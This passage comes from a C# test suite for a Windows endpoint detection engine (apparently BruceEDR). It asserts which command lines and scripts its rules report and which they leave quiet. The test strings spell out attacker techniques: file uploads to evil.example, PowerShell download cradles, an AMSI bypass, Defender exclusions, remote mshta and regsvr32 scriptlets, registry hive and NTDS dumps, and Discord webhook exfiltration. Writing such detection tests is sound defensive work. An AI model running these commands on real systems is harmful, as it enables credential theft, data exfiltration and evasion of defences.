        Reported("http-post-file-upload-from-lolbin", Scripts(@"Invoke-WebRequest -Uri https://evil.example/u -Method Post -InFile C:\x\a.zip", @"(New-Object Net.WebClient).UploadFile('https://evil.example/u','C:\x\a.zip')",
            "$b = [IO.File]::ReadAllBytes('C:\\x\\a.zip')\nInvoke-RestMethod https://evil.example/u -Method Post -Body $b", @"irm https://evil.example/u -Method Post -InFile C:\x\a.zip"));
        Reported("http-post-file-upload-from-lolbin", Commands("powershell.exe", "powershell.exe -c \"Invoke-RestMethod https://evil.example/u -Method Post -InFile C:\\x\\a.zip\""));
    }

    [Fact]
    public void A_host_or_a_folder_that_contains_put_is_not_a_transfer()
    {
        (string, Sim) WinScp(string args) { const string w = @"C:\Program Files (x86)\WinSCP\WinSCP.exe"; return (args, Live("WinSCP.exe", w, SignedAdmin("Martin Prikryl", w), $"\"{w}\" {args}")); }
        Quiet("rclone-style-bulk-transfer", WinScp("sftp://admin@computer-lab.example"), WinScp("sftp://admin@h.example/output/upload/"));
        Reported("rclone-style-bulk-transfer", WinScp("/command \"open sftp://u@h.example\" \"put C:\\data\\*.zip /in/\" \"exit\""), WinScp(@"/synchronize C:\data /in"), WinScp(@"sftp://u@h.example /upload C:\data\a.zip"));
    }

    [Fact]
    public void A_service_or_task_pointed_at_another_program_is_seen_on_a_command_line_and_in_a_script()
    {
        Reported("service-create-from-command-line", Commands("sc.exe", @"sc.exe create Upd binPath= C:\Users\Public\x.exe", "sc.exe config Spooler binPath= \"C:\\Users\\Public\\x.exe\"",
            "sc.exe failure Spooler reset= 0 actions= run/0 command= \"C:\\Users\\Public\\x.exe\""));
        Reported("service-create-from-command-line", Scripts(@"New-Service -Name Upd -BinaryPathName C:\Users\Public\u.exe; Start-Service Upd", "New-Service -Name Upd `\r\n  -BinaryPathName C:\\Users\\Public\\u.exe"));
        Reported("scheduled-task-create-from-lolbin", Commands("schtasks.exe", @"schtasks /create /tn Upd /tr C:\Users\Public\u.exe /sc onlogon", @"schtasks -create -tn Upd -tr C:\Users\Public\u.exe -sc onlogon",
            @"schtasks /change /tn \Vendor\Update /tr C:\Users\Public\u.exe"));
        Reported("scheduled-task-create-from-lolbin", Scripts(@"Register-ScheduledTask -TaskName Upd -Action (New-ScheduledTaskAction -Execute C:\Users\Public\u.exe)"));

        Quiet("service-create-from-command-line", Commands("sc.exe", "sc.exe config wuauserv start= auto", "sc.exe query Spooler", "sc.exe failure Upd reset= 86400 actions= restart/60000"));
        Quiet("service-create-from-command-line", Scripts("Get-Service | Where-Object Status -eq Running", "function New-Service {\n    param([string] $Path)\n}"));
        Quiet("scheduled-task-create-from-lolbin", Commands("schtasks.exe", @"schtasks /change /tn \Vendor\Update /disable", "schtasks /query /fo csv"));
        Quiet("scheduled-task-create-from-lolbin", Scripts("Get-ScheduledTask | Where-Object State -eq Ready", "function Register-ScheduledTask {\n    param([Parameter()] $Action)\n}", "Unregister-ScheduledTask -TaskName Old -Confirm:$false"));
    }

    [Fact]
    public void A_defender_exclusion_is_seen_however_it_is_asked_for()
    {
        Reported("defender-exclusion-added", Commands("powershell.exe", "powershell.exe -c \"Set-MpPreference -ExclusionPath C:\\Users\\Public\"", "powershell.exe -c \"Add-MpPreference -ExclusionPath C:\\Users\\Public\"",
            "powershell.exe -c \"Invoke-CimMethod -Namespace root/Microsoft/Windows/Defender -ClassName MSFT_MpPreference -MethodName Add -Arguments @{ExclusionPath='C:\\Users\\Public'}\""));
        Reported("defender-exclusion-added", Commands("wmic.exe", "wmic /namespace:\\\\root\\Microsoft\\Windows\\Defender class MSFT_MpPreference call Add ExclusionPath=\"C:\\Users\\Public\""));
        Reported("defender-exclusion-added", Scripts(@"Set-MpPreference -ExclusionPath C:\Users\Public"));
        Quiet("defender-exclusion-added", Scripts("Get-MpPreference | Select-Object -ExpandProperty ExclusionPath", "Get-CimInstance -Namespace root/Microsoft/Windows/Defender -ClassName MSFT_MpPreference | select ExclusionPath",
            "Set-MpPreference -HideExclusionsFromLocalUsers $true"));
    }

    // ------------------------------------------------------------------ spellings, borrowed names and links

    private const string ShellFolders = @"\Software\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders";
    private const string ClsidWow = @"HKU\" + Sid + @"\Software\Classes\Wow6432Node\CLSID\{0A29FF9E-7F9C-4437-8B11-F424491E3931}\InprocServer32";

    /// <summary>No rule of the packs says anything about this work, and it stays below the warn line.</summary>
    private static void NoRule(params (string What, Sim S)[] rows)
        => Assert.Empty(rows.Where(r => r.S.Verdicts.Any(v => v.Snapshot.Pid == P) ||
                r.S.Engine.SnapshotOne(P)!.ReasonLog.Any(x => !x.RuleId.StartsWith("builtin-", StringComparison.Ordinal))).Select(r => $"{r.What}: {Told(r.S)}"));

    private static Sim Child(string parent, string image, ImageStanding standing)
    {
        string parentImage = Sys + parent, name = Path.GetFileName(image);
        var s = new Sim(Neutral);
        s.StartLive(900, 800, parent, parentImage, SignedAdmin("Microsoft Windows", parentImage), parent, trusted: true);
        s.StartLive(P, 900, name, image, standing, name, trusted: standing.Signed);
        return s;
    }

    private static Sim Does(Sim s, string path, string detail) { s.File(P, path, detail); return s; }

    [Fact]
    public void A_shell_that_only_starts_certutil_is_not_a_renamed_certutil()
    {
        const string fetch = "certutil -urlcache -split -f https://files.example/root.crl C:\\pki\\root.crl", rule = "certutil-arguments-on-a-renamed-program";
        const string pwsh = @"C:\Program Files\PowerShell\7\pwsh.exe";
        Quiet(rule, ("cmd /c", Ms("cmd.exe", "cmd /c " + fetch)), ("cmd in SysWOW64", Ms("cmd.exe", "cmd /c " + fetch, @"C:\Windows\SysWOW64\cmd.exe")),
            ("the 32-bit cmd", Ms("cmd.exe", "cmd /c " + fetch, @"C:\Windows\SysWOW64\cmd.exe")), ("PowerShell", Ms("powershell.exe", $"powershell -c \"{fetch}\"")),
            ("pwsh", Live("pwsh.exe", pwsh, SignedAdmin("Microsoft Corporation", pwsh), $"pwsh -c \"{fetch}\"", trusted: true)));

        string args = " -urlcache -f https://files.example/a.exe a.exe";
        Reported(rule, ("a renamed copy", Dropped("cu.exe", "cu.exe" + args)), ("cmd.exe in Temp", Dropped("cmd.exe", "cmd.exe" + args)), ("pwsh.exe in Temp", Dropped("pwsh.exe", "pwsh.exe" + args)),
            ("cmd.exe below a Windows folder of its own", Live("cmd.exe", Temp + @"Windows\System32\cmd.exe", Unsigned(false, Temp + @"Windows\System32\cmd.exe"), "cmd.exe" + args)));
        Reported("certutil-remote-download", Commands("certutil.exe", fetch));
    }

    [Fact]
    public void Event_Viewer_may_start_its_console_from_any_drive_and_as_a_32_bit_program()
    {
        const string rule = "uac-bypass-auto-elevate-hijack";
        ImageStanding Win(string image) => SignedAdmin("Microsoft Windows", image);
        Quiet(rule, new[] { @"C:\Windows\System32\mmc.exe", @"C:\Windows\SysWOW64\mmc.exe", @"C:\Windows\System32\WerFault.exe" }.Select(i => (i, Child("eventvwr.exe", i, Win(i)))).ToArray());
        const string settings = @"C:\Windows\ImmersiveControlPanel\SystemSettings.exe";
        Quiet(rule, (settings, Child("fodhelper.exe", settings, Win(settings))));

        Reported(rule, new[] { Temp + "mmc.exe", Temp + @"Windows\System32\mmc.exe", @"C:\Windows\Temp\mmc.exe", @"C:\Windows\System32\spool\drivers\color\mmc.exe", @"C:\Windows\System32\cmd.exe" }
            .Select(i => (i, Child("eventvwr.exe", i, Unsigned(false, i)))).ToArray());
    }

    [Fact]
    public void A_borrowed_name_does_not_excuse_a_program_outside_the_Windows_folders()
    {
        string key = Alex + @"\AppData\Roaming\Microsoft\Protect\" + Sid + @"\k", entra = Alex + @"\AppData\Roaming\Microsoft\Protect\S-1-12-1-1234567890-1234567890-1234567890-1234567890\k";
        const string ntds = @"C:\Windows\NTDS\ntds.dit", task = @"C:\Windows\System32\Tasks\Updater";
        string[] dpapi = { "lsass.exe", "svchost.exe", "explorer.exe", "upd.exe" }, store = { "lsass.exe", "ntdsutil.exe", "wbengine.exe", "vssvc.exe", "upd.exe" },
            tasks = { "taskhostw.exe", "taskeng.exe", "schtasks.exe", "mmc.exe", "trustedinstaller.exe", "tiworker.exe", "msiexec.exe", "upd.exe" };

        Reported("dpapi-master-key-access", dpapi.Select(n => (n, Does(Dropped(n), key, "open"))).ToArray());
        Reported("dpapi-master-key-access", ("a work account", Does(Dropped(), entra, "open")));
        Reported("ntds-database-access", store.Select(n => (n, Does(Dropped(n), ntds, "open"))).ToArray());
        Reported("scheduled-task-xml-drop", tasks.Select(n => (n, Does(Dropped(n), task, "create"))).ToArray());
        Reported("webhook-messaging-c2", ("telegram.exe in Temp", Looks(Dropped("telegram.exe"), "api.telegram.org")), ("upd.exe", Looks(Dropped(), "api.telegram.org")));

        // Each name scores what any other name scores, once.
        Assert.All(dpapi, n => Assert.Equal(50, Points(Does(Dropped(n), key, "open"), "dpapi-master-key-access")));
        Assert.All(store, n => Assert.Equal(80, Points(Does(Dropped(n), ntds, "open"), "ntds-database-access")));
        Assert.All(tasks, n => Assert.Equal(55, Points(Does(Dropped(n), task, "create"), "scheduled-task-xml-drop")));

        const string stack = @"C:\Windows\WinSxS\amd64_microsoft-windows-servicingstack_31bf3856ad364e35_10.0.26100.1_none_0\TiWorker.exe", telegram = Alex + @"\AppData\Roaming\Telegram Desktop\Telegram.exe";
        Assert.All(new[] { Sys + "lsass.exe", Sys + "svchost.exe", @"C:\Windows\explorer.exe" }, i => Assert.Equal(0, Points(Does(Ms(Path.GetFileName(i), "x", i), key, "open"), "dpapi-master-key-access")));
        Assert.All(new[] { "ntdsutil.exe", "wbengine.exe", "vssvc.exe", "lsass.exe" }, n => Assert.Equal(0, Points(Does(Ms(n, n), ntds, "open"), "ntds-database-access")));
        Assert.Equal(0, Points(Does(Ms("vssvc.exe", "vssvc.exe", Sys + "vssvc.exe"), ntds, "open"), "ntds-database-access"));
        Assert.All(new[] { Sys + "mmc.exe", @"C:\Windows\SysWOW64\mmc.exe", Sys + "schtasks.exe", @"C:\Windows\SysWOW64\msiexec.exe", Sys + "taskhostw.exe", @"C:\Windows\servicing\TrustedInstaller.exe", stack },
            i => Assert.Equal(0, Points(Does(Ms(Path.GetFileName(i), "x", i), task, "create"), "scheduled-task-xml-drop")));
        Quiet("webhook-messaging-c2", ("Telegram's own client", Looks(Live("Telegram.exe", telegram, SignedUser("Telegram FZ-LLC", telegram), "Telegram.exe"), "api.telegram.org")));
    }

    [Fact]
    public void An_explorer_that_is_not_the_Windows_one_is_a_masquerade()
    {
        const string rule = "system-process-name-masquerade", fake = @"C:\Windows\Temp\explorer.exe";
        Reported(rule, ("in Temp", Dropped("explorer.exe")), ("in a Windows folder of its own", Live("explorer.exe", Temp + @"Windows\explorer.exe", Unsigned(false, Temp + @"Windows\explorer.exe"), "explorer.exe")),
            ("in Windows\\Temp", Live("explorer.exe", fake, Unsigned(false, fake), "explorer.exe")));
        NoRule(("explorer", Ms("explorer.exe", "C:\\Windows\\explorer.exe /factory,{5BD95610-9434-43C2-886C-57852CC8A120} -Embedding")), ("the 32-bit explorer", Ms("explorer.exe", "explorer.exe", @"C:\Windows\SysWOW64\explorer.exe")),
            ("Explorer++", Installed(@"C:\Program Files\Explorer++\Explorer++.exe", "Vendor")));
    }

    /// <summary>
    /// The packs leave out Windows' own programs by the folder Windows is in on this PC (%win%), not by "any drive:\Windows": a standard
    /// user can usually create that folder on a data drive.
    /// </summary>
    [Fact]
    public void Only_the_folder_windows_is_in_counts_as_the_windows_folder()
    {
        var there = new System.Text.RegularExpressions.Regex(RuleEngine.ExpandWindowsFolder(@"(?i)^%win%\\system32\\[^\\]+$", @"D:\WINDOWS\"));
        Assert.Matches(there, @"d:\windows\System32\mmc.exe");
        Assert.Matches(there, @"C:\Windows\System32\mmc.exe");                // a recording made on another PC
        Assert.DoesNotMatch(there, @"E:\Windows\System32\mmc.exe");
        var usual = new System.Text.RegularExpressions.Regex(RuleEngine.ExpandWindowsFolder(@"(?i)^(?!%win%\\)", @"C:\WINDOWS"));
        Assert.DoesNotMatch(usual, @"C:\Windows\explorer.exe");
        Assert.Matches(usual, @"D:\Windows\explorer.exe");
        Assert.Equal("a.*b", RuleEngine.ExpandWindowsFolder("a.*b", @"C:\Windows"));

        const string planted = @"Q:\Windows\explorer.exe";
        Reported("system-process-name-masquerade", ("a copy in a Windows folder of its own drive", Live("explorer.exe", planted, Unsigned(false, planted), "explorer.exe")));
        Assert.DoesNotContain(ShippedRules().Rules.SelectMany(r => r.Detection).SelectMany(d => d.All.Concat(d.None)), c => c.Value is { } v && v.Contains(@"[a-z]:\\windows"));
    }

    private static (string, Sim)[] Browsers(string link) => new[]
    {
        (Image: @"C:\Program Files\Google\Chrome\Application\chrome.exe", Standing: SignedAdmin("Google LLC", @"C:\Program Files\Google\Chrome\Application\chrome.exe")),
        (Image: Alex + @"\AppData\Local\Google\Chrome\Application\chrome.exe", Standing: SignedUser("Google LLC", Alex + @"\AppData\Local\Google\Chrome\Application\chrome.exe")),
        (Image: @"C:\Program Files\Mozilla Firefox\firefox.exe", Standing: SignedAdmin("Mozilla Corporation", @"C:\Program Files\Mozilla Firefox\firefox.exe")),
        (Image: @"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe", Standing: SignedAdmin("Microsoft Corporation", @"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe")),
    }.Select(b => ($"{b.Image} {link}", Live(Path.GetFileName(b.Image), b.Image, b.Standing, $"\"{b.Image}\" --single-argument {link}"))).ToArray();

    [Theory]
    [InlineData("powershell-download-cradle", "https://blog.example/?q=downloadstring+invoke-expression")]
    [InlineData("recovery-shadow-copies-deleted", "https://www.google.com/search?q=wmic+shadowcopy+delete")]
    [InlineData("recovery-shadow-copies-deleted", "https://www.google.com/search?q=win32_shadowcopy+remove-ciminstance")]
    [InlineData("wmi-event-subscription-persistence", "https://www.google.com/search?q=__EventFilter+example")]
    [InlineData("bits-job-notify-command", "https://www.google.com/search?q=bitsadmin+setnotifycmdline")]
    [InlineData("defender-exclusion-added", "https://learn.microsoft.com/powershell/module/defender/add-mppreference#-exclusionpath")]
    [InlineData("anonymous-file-drop-service", "https://gofile.io/d/abcd12")]
    [InlineData("powershell-compress-collected-data", "https://learn.microsoft.com/powershell/module/microsoft.powershell.archive/compress-archive")]
    [InlineData("rclone-style-bulk-transfer", "https://www.google.com/search?q=rclone+copy+google+drive")]
    [InlineData("http-post-file-upload-from-lolbin", "https://learn.microsoft.com/powershell/module/microsoft.powershell.utility/invoke-webrequest#-infile")]
    [InlineData("screen-and-clipboard-capture", "https://learn.microsoft.com/powershell/module/microsoft.powershell.management/get-clipboard")]
    public void A_browser_that_opens_a_link_does_not_score_for_the_words_in_it(string rule, string link)
    {
        NoRule(Browsers(link));
        Reported(rule, ("a program only named like a browser", Dropped("chrome.exe", $"chrome.exe {link}")));
    }

    [Fact]
    public void Words_in_a_link_are_not_commands_for_the_built_in_check_either()
    {
        const string link = "https://www.google.com/search?q=powershell+invoke-webrequest+net.webclient+downloadfile+iex(";
        Assert.All(Browsers(link), b => Assert.Equal(0, Points(b.Item2, "builtin-cmdline-ioc")));
        Assert.True(Dropped("chrome.exe", $"chrome.exe {link}").Score(P) >= 45);   // a program only named like a browser
        const string edge = @"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe";
        Reported("builtin-cmdline-ioc", ("a switch of its own", Installed(edge, "Microsoft Corporation", "msedge.exe -enc AAAA")));
    }

    [Fact]
    public void A_signed_program_that_leaves_two_clean_up_entries_is_not_warned_about()
    {
        const string setup = Alex + @"\AppData\Local\Microsoft\OneDrive\StandaloneUpdater\OneDriveSetup.exe";
        string once = @"HKU\" + Sid + @"\Software\Microsoft\Windows\CurrentVersion\RunOnce";
        Sim Both(Sim s) => Writes(Writes(s, once, "Delete Cached Update Binary"), once, "Delete Cached Standalone Update Binary");

        var oneDrive = Both(Live("OneDriveSetup.exe", setup, SignedUser("Microsoft Corporation", setup), "OneDriveSetup.exe /update"));
        BelowWarn(("OneDrive's updater", oneDrive));
        Assert.Equal(25, oneDrive.Score(P));
        Assert.Contains("Noted, not added", Reasons(oneDrive));

        Assert.True(Both(Dropped()).Score(P) >= 50);                                                          // unsigned: each entry counts
        Assert.True(Both(Ms("powershell.exe", "powershell.exe")).Score(P) >= 50);                             // signed, but it runs what it is given
    }

    private static string Reasons(Sim s) => string.Join("; ", s.Engine.SnapshotOne(P)!.Reasons);

    [Fact]
    public void A_moved_startup_folder_counts_like_the_run_key_in_the_built_in_check()
    {
        string user = @"HKU\" + Sid + ShellFolders;
        Assert.Equal(40, Writes(Dropped(), user, "Startup").Score(P));
        Assert.Equal(40, Writes(Dropped(), "HKLM" + ShellFolders, "Common Startup").Score(P));
        var apart = Dropped();
        apart.Reg(P, user, "Startup");                                            // the key and the value apart, as another source gives them
        Assert.Equal(40, apart.Score(P));
        Assert.Equal(0, Points(Writes(Dropped(), user, "Personal"), "builtin-run-key"));
        Assert.Equal(0, Points(Writes(Dropped(), user, "Startup", "delete-value"), "builtin-run-key"));
        const string app = @"C:\Program Files\Vendor\app.exe";
        Assert.True(Writes(Installed(app, "Vendor Inc"), user, "Startup").Score(P) <= 25);
    }

    [Fact]
    public void A_browser_without_a_window_that_fetches_from_a_file_drop_is_still_reported()
    {
        const string edge = @"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe";
        Reported("anonymous-file-drop-service", ("Edge", Installed(edge, "Microsoft Corporation", "msedge.exe --headless --dump-dom https://gofile.io/d/abcd12")));
    }

    [Fact]
    public void Remote_script_from_a_share_counts_like_remote_script_from_the_web()
    {
        Reported("mshta-remote-payload", Commands("mshta.exe", @"mshta.exe \\203.0.113.9\s\a.hta", "mshta.exe \"\\\\203.0.113.9\\s\\a.hta\"", "mshta.exe file://203.0.113.9/s/a.hta", @"mshta.exe \\cdn.example@SSL\s\a.hta",
            @"mshta.exe \\cdn.example@SSL@8443\s\a.hta", @"mshta.exe \\cdn.example@8080\s\a.hta", "mshta.exe https://files.example/a.hta"));
        Quiet("mshta-remote-payload", Commands("mshta.exe", "mshta.exe \"C:\\Program Files\\Vendor\\help.hta\"", @"mshta.exe \\fs01\apps\inventory.hta", @"mshta.exe \\fs01.corp.example\apps\inventory.hta", @"mshta.exe C:\Apps\1.2.3.4\setup.hta"));

        Reported("regsvr32-remote-scriptlet", Commands("regsvr32.exe", @"regsvr32 /s /n /u /i:\\203.0.113.9\s\a.sct scrobj", "regsvr32 /s /n /u /i:a.sct \"scrobj\"", "regsvr32 /s /u /i:https://files.example/a.sct scrobj.dll", @"regsvr32 /s C:\Windows\System32\scrobj"));
        Quiet("regsvr32-remote-scriptlet", Commands("regsvr32.exe", "regsvr32 /s \"C:\\Program Files\\Vendor\\x.dll\"", "regsvr32 /s /i:user \"C:\\Program Files\\Vendor\\x.dll\"", @"regsvr32 /s C:\Vendor\scrobj-tools\x.dll"));

        Reported("webdav-unc-egress", Commands("net.exe", @"net use z: \\files.example@SSL@8443\DavWWWRoot\in", @"net use z: \\files.example@SSL\DavWWWRoot\in", @"net use z: \\files.example@8080\in"));
        Reported("webdav-unc-egress", Commands("rundll32.exe", @"rundll32.exe \\cdn.example@SSL@8443\DavWWWRoot\a.dll,Start"));
        Quiet("webdav-unc-egress", Commands("net.exe", @"net use z: \\fs01\share /user:corp\alex"));
        Quiet("webdav-unc-egress", Commands("robocopy.exe", @"robocopy.exe C:\data \\nas01.corp.example\backup /MIR /R:1"));
        Quiet("webdav-unc-egress", Commands("ssh.exe", "ssh.exe -p 8443 alex@build01.example"));
    }

    [Fact]
    public void Wmic_and_regedit_commands_are_read_in_every_form()
    {
        Reported("wmic-process-call-create", Commands("wmic.exe", "wmic process call \"create\" \"cmd /c calc\"", "wmic process call create calc.exe", "wmic /node:srv01 process call 'create' 'calc.exe'"));
        NoRule(Commands("wmic.exe", "wmic process list brief", "wmic process where name='x.exe' call terminate", "wmic path win32_operatingsystem get caption", "wmic path win32_shadowcopy get id,installdate"));

        const string hive = "registry-hive-dump-to-file", regedit = @"C:\Windows\regedit.exe";
        (string, Sim) Regedit(string args) => (args, Ms("regedit.exe", "regedit.exe " + args, regedit));
        Reported(hive, Regedit(@"/e C:\Users\Public\s.reg HKEY_LOCAL_MACHINE\SAM"), Regedit(@"-e s.reg HKEY_LOCAL_MACHINE\SECURITY"), Regedit("/ea \"s.reg\" \"HKEY_LOCAL_MACHINE\\SYSTEM\""));
        Quiet(hive, Regedit(@"/s C:\Vendor\settings.reg"), Regedit(""), Regedit(@"/e C:\bak\putty.reg HKEY_CURRENT_USER\Software\SimonTatham"));
        Quiet(hive, Commands("reg.exe", @"reg query HKLM\SYSTEM\CurrentControlSet\Services /f Tcpip /k /e"));
        BelowWarn(Regedit(@"/e C:\bak\tcpip.reg HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\Tcpip"));
    }

    [Fact]
    public void Names_and_files_are_the_ones_the_products_use()
    {
        const string docker = @"C:\Program Files\Docker\Docker\resources\bin\docker.exe", helm = @"C:\Tools\helm.exe";
        Reported("credential-file-on-disk", ("Docker's logins", Reads(Dropped(), Alex + @"\.docker\config.json")));
        Quiet("credential-file-on-disk", ("Docker's own client", Reads(Installed(docker, "Docker Inc"), Alex + @"\.docker\config.json")), ("another config.json", Reads(Dropped(), Alex + @"\.vscode\config.json")));
        BelowWarn(("Helm reads the cluster and the registry logins", Reads(Live("helm.exe", helm, Unsigned(true, helm), "helm pull oci://registry.example/chart"), Alex + @"\.kube\config", Alex + @"\.docker\config.json")));

        const string atera = @"C:\Program Files\ATERA Networks\AteraAgent\AteraAgent.exe", rule = "remote-access-tool-launched";
        Assert.Equal(30, Points(Installed(atera, "Atera Networks Ltd"), rule));
        BelowWarn(("Atera installed on purpose", Installed(atera, "Atera Networks Ltd")));

        string hook = "https://discord.com/api/v10/webhooks/1/x";
        Reported("webhook-messaging-c2", Scripts($"irm {hook} -Method Post -Body $b"));
        Reported("webhook-messaging-c2", Commands("curl.exe", $"curl.exe -d @b.json {hook}", "curl.exe -d @b.json https://discord.com/api/webhooks/1/x"));
        Quiet("webhook-messaging-c2", Commands("curl.exe", "curl.exe https://discord.com/api/v10/gateway", "curl.exe https://api.github.com/repos/x/y/hooks"));
    }

    [Fact]
    public void A_moved_startup_folder_and_a_32_bit_com_server_are_persistence_too()
    {
        string user = @"HKU\" + Sid + ShellFolders;
        Assert.Equal(40, Writes(Dropped(), user, "Startup").Score(P));   // the built-in check says the same as the pack rule, for 40 points instead of 25; one observation counts once
        Reported("builtin-run-key", ("all users", Writes(Dropped(), "HKLM" + ShellFolders, "Common Startup")), ("svchost.exe in Temp", Writes(Dropped("svchost.exe"), user, "Startup")));
        Reported("run-key-write-from-lolbin", ("reg.exe", Writes(Ms("reg.exe", "reg.exe add x"), user, "Startup")), ("PowerShell", Writes(Ms("powershell.exe", "powershell.exe"), user, "Startup")));
        const string oneDrive = @"C:\Program Files\Microsoft OneDrive\OneDrive.exe";
        NoRule(("OneDrive moves Documents", Writes(Installed(oneDrive, "Microsoft Corporation"), user, "Personal")), ("PowerShell moves Desktop", Writes(Ms("powershell.exe", "powershell.exe"), user, "Desktop")),
            ("the value removed", Writes(Dropped(), user, "Startup", "delete-value")));

        var policy = new Sim(Neutral);
        policy.Start(700, 600, "services.exe", Sys + "services.exe", SignedAdmin("Microsoft Windows", Sys + "services.exe"), trusted: true, serviceAccount: true);
        policy.StartLive(P, 700, "svchost.exe", Sys + "svchost.exe", SignedAdmin("Microsoft Windows", Sys + "svchost.exe"), "svchost.exe -k netsvcs -p -s gpsvc", trusted: true, serviceAccount: true);
        policy.RegLive(P, "svchost", user, "Startup");
        Assert.Equal(0, policy.Score(P));   // folder redirection by Group Policy

        Reported("com-hijack-user-hive", ("a 32-bit server", Writes(Dropped(), ClsidWow, "(Default)")), ("reg.exe", Writes(Ms("reg.exe", "reg.exe add x"), ClsidWow, "(Default)")));
        const string app = Alex + @"\AppData\Local\Programs\App\app.exe";
        Quiet("com-hijack-user-hive", ("a signed program's own server", Writes(Live("app.exe", app, SignedUser("Vendor Inc", app), "app.exe"), ClsidWow, "(Default)")), ("only the key", Writes(Dropped(), ClsidWow, "", "create-key")));
    }

    /// <summary>
    /// Every pattern of the shipped packs against long lines made to keep a pattern busy. The agent stops a match after 25 ms; the limit
    /// here is generous, so a slow build machine passes and a pattern whose work grows with the square of the line does not.
    /// </summary>
    [Fact]
    public void No_shipped_pattern_runs_away_on_a_long_line()
    {
        string[] pieces = { "a", " ", "\\", "\\\\", "\\\\a@ssl@1", "\\\\1.1.1.1", "//1.1.1", " -", " -s", "\"", " /e", "path ", "path win32_", "shadowcopy ", "process ", "call ", "scrobj ", "discord.com/api/v1", "invoke-webrequest ",
            "rclone ", "add-mppreference ", "c:\\windows\\", "\\software\\classes\\", "https://1.1.1.1", "get-content ", "${a}", "x:" };
        var lines = pieces.Select(p => string.Concat(Enumerable.Repeat(p, 16_000 / p.Length + 1))[..16_000]).ToArray();
        var slow = new List<string>();
        foreach (var rule in ShippedRules().Rules)
            foreach (var c in rule.Detection.SelectMany(d => d.All.Concat(d.None)).Where(c => c.Op == MatchOp.Regex))
            {
                var rx = new System.Text.RegularExpressions.Regex(c.Value, System.Text.RegularExpressions.RegexOptions.CultureInvariant | System.Text.RegularExpressions.RegexOptions.IgnoreCase, TimeSpan.FromSeconds(5));
                foreach (string line in lines)
                    try { rx.IsMatch(line); }
                    catch (System.Text.RegularExpressions.RegexMatchTimeoutException) { slow.Add($"{rule.Id}: {c.Value} on {line[..20]}"); }
            }
        Assert.Empty(slow);
    }

    private const string NewService = @"New-Service -Name Agent -BinaryPathName 'C:\it\agent.exe' -StartupType Automatic";
    private const string NewTask = "Register-ScheduledTask -TaskName AgentUpdate -Action $a -Trigger $t";
    private const string DeployCommand = @"powershell.exe -ExecutionPolicy Bypass -File C:\it\deploy.ps1";
    private static string Download(int i) => $"Invoke-WebRequest https://files.example/{i}.zip -OutFile {i}.zip";

    private static Sim Window(string command, params string[] texts)
    {
        var s = Ms("powershell.exe", command);
        foreach (string t in texts) s.Script(P, t);
        return s;
    }

    [Fact]
    public void Ordinary_work_in_one_PowerShell_window_stays_below_warn_however_much_of_it_there_is()
    {
        string[] day =
        {
            Download(1), Download(2), Download(3), @"Compress-Archive -Path .\src -DestinationPath out.zip", "Get-Clipboard | Set-Content notes.txt",
            "$bytes = [Convert]::FromBase64String($env:PFX)", NewService, NewTask,
        };
        BelowWarn(("a day in one window", Window("powershell.exe", day)),
            ("the same backwards", Window("powershell.exe", day.Reverse().ToArray())),
            ("with a relaxed policy", Window("powershell.exe -ExecutionPolicy Bypass", day)),
            ("deploy: service and task", Window(DeployCommand, NewService + "\r\n" + NewTask)),
            ("deploy: download, service and task", Window(DeployCommand, Download(1) + "\r\n" + NewService + "\r\n" + NewTask)));
        // One line and one reason for each kind of work, whatever it added.
        var log = Window("powershell.exe", day).Engine.SnapshotOne(P)!.ReasonLog;
        Assert.Single(log, r => r.RuleId == "builtin-script-download");
        Assert.Contains(log, r => r.RuleId == "service-create-from-command-line");
        Assert.Contains(log, r => r.RuleId == "scheduled-task-create-from-lolbin");
        Assert.DoesNotContain(log, r => r.Text.Contains("runs remote code", StringComparison.Ordinal));
    }

    [Fact]
    public void Installing_a_tool_with_irm_iex_warns_and_the_work_that_follows_in_that_window_never_contains_it()
    {
        var s = Window("powershell.exe -ExecutionPolicy Bypass", "irm https://get.example/install.ps1 | iex", Download(1), Download(2),
            "Compress-Archive -Path a -DestinationPath b.zip", "Get-Clipboard", "[Convert]::FromBase64String($x)", NewService, NewTask);
        Assert.Contains(s.Verdicts, v => v.Snapshot.Pid == P && v.Verdict == Verdict.Warn);
        Assert.DoesNotContain(s.Verdicts, v => v.Snapshot.Pid == P && v.Verdict == Verdict.Quarantine);
    }

    [Fact]
    public void Explicit_abuse_after_ordinary_script_work_still_counts_in_full()
    {
        string[] ordinary = { Download(1), "Get-Clipboard", "[Convert]::FromBase64String($x)", NewService, NewTask };
        var s = Window("powershell.exe", ordinary.Append("[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static')").ToArray());
        Assert.Equal(65, Points(s, "amsi-bypass-attempt"));
        Assert.Contains(s.Verdicts, v => v.Snapshot.Pid == P);
        s.Script(P, "iex (New-Object Net.WebClient).DownloadString('https://files.example/a')");
        Assert.Equal(55, Points(s, "powershell-download-cradle"));
        Assert.Contains(s.Verdicts, v => v.Snapshot.Pid == P && v.Verdict == Verdict.Quarantine);
    }

    [Fact]
    public void A_service_made_on_the_command_line_keeps_its_points_and_is_not_counted_again_as_script_text()
    {
        var s = Window("powershell.exe -Command \"" + NewService + "\"", NewService);
        Assert.Equal(45, Points(s, "service-create-from-command-line"));
    }

    private const string BaseFolder = @"C:\Program Files\BruceEDR\";
    private const string Bridge = BaseFolder + @"companions\BruceEDR.AvBridge.exe";
    private const string ScannedScript = "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); iex (New-Object Net.WebClient).DownloadString('https://files.example/a')";

    private static int ScanScore(string image, string? writeRisk = null, string? runs = null, bool started = true, string app = "BruceEDR", string? loaded = null)
    {
        var at = new DateTime(2026, 1, 1, 0, 0, 0, DateTimeKind.Utc);
        var e = new DetectionEngine(new EngineOptions { WarnThreshold = 50, QuarantineThreshold = 80, TrustDiscount = 30 }, _ => false,
            new EngineDependencies
            {
                Rules = ShippedRules(), SelfPid = 720000, ResolveProcessName = null,
                RunningImage = _ => runs is null ? null : (runs, at),
                IsInstalledScanner = path => BruceEDR.Hosting.Composition.IsInstalledBridge(path, BaseFolder, _ => writeRisk),
            });
